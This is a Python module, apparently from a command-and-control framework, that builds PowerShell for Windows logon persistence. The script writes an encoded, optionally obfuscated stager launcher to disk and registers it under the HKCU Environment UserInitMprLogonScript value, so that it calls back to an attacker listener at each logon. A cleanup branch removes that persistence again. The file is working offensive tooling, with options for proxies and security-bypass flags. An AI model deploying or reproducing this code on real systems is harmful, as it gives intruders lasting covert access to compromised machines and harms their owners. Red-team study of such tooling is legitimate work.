from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        listener_name = params["Listener"]
        language = params["Language"]
        script_path = params["ScriptPath"]
        cleanup = params["Cleanup"]
        obf = params["Obfuscate"]
        obf_cmd = params["ObfuscateCommand"]
        bypasses = params["Bypasses"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]

        if cleanup:
            script = "$scriptFile = $ExecutionContext.InvokeCommand.ExpandString('"
            script += script_path + "');\n"
            script += (
                "Remove-Item -Path $scriptFile -Force -ErrorAction SilentlyContinue;\n"
            )
            script += "$regResult = REG.exe DELETE 'HKCU\\Environment' /v UserInitMprLogonScript /f 2>&1;\n"
            script += 'if ($LASTEXITCODE -ne 0) { Write-Output "[-] REG.exe DELETE failed: $regResult" }\n'
            script += "else { Write-Output '[+] Logon script persistence removed.' }"

            return context.finish_inline(script)

        if not listener_name:
            raise ModuleValidationException("Listener is required.")

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            raise ModuleValidationException(f"[!] Invalid listener: {listener_name}")

        lang = language.lower()
        try:
            if lang == "powershell":
                launcher = context.main_menu.stagergenv2.generate_launcher(
                    listener_name=listener_name,
                    language="powershell",
                    encode=True,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    user_agent=user_agent,
                    proxy=proxy,
                    proxy_creds=proxy_creds,
                    bypasses=bypasses,
                )
            elif lang in ("csharp", "ironpython"):
                launcher = context.main_menu.stagergenv2.generate_exe_oneliner(
                    language=lang,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    encode=True,
                    listener_name=listener_name,
                )
            elif lang == "go":
                launcher = context.main_menu.stagergenv2.generate_go_exe_oneliner(
                    language=lang,
                    obfuscate=obf,
                    obfuscation_command=obf_cmd,
                    encode=True,
                    listener_name=listener_name,
                )
            else:
                raise ModuleValidationException(f"Language '{language}' not supported.")
        except ModuleValidationException:
            raise
        except Exception as e:
            raise ModuleValidationException(
                f"[!] Launcher generation failed for {language}: {e}"
            ) from e

        if not launcher or not launcher.strip():
            raise ModuleValidationException("[!] Error in launcher command generation.")

        script = "$scriptFile = $ExecutionContext.InvokeCommand.ExpandString('"
        script += script_path + "');\n"
        # Escape single quotes for PowerShell single-quoted string context
        script += "[System.IO.File]::WriteAllText($scriptFile, '"
        script += launcher.replace("'", "''") + "');\n"
        script += "Write-Output '[+] Created logon script:' $scriptFile;\n"
        script += "$regResult = REG.exe ADD 'HKCU\\Environment' /v UserInitMprLogonScript /t REG_SZ /d $scriptFile /f 2>&1;\n"
        script += 'if ($LASTEXITCODE -ne 0) { Write-Output "[-] REG.exe ADD failed: $regResult" }\n'
        script += (
            "else { Write-Output '[+] Set UserInitMprLogonScript registry value.' };\n"
        )
        script += "$regVal = (Get-ItemProperty -Path 'HKCU:\\Environment' -Name 'UserInitMprLogonScript' -ErrorAction SilentlyContinue).UserInitMprLogonScript;\n"
        script += 'if ($regVal) { Write-Output "[+] Verified: UserInitMprLogonScript = $regVal" }\n'
        script += "else { Write-Output '[-] Failed to verify registry value.' }"

        return context.finish_inline(script)
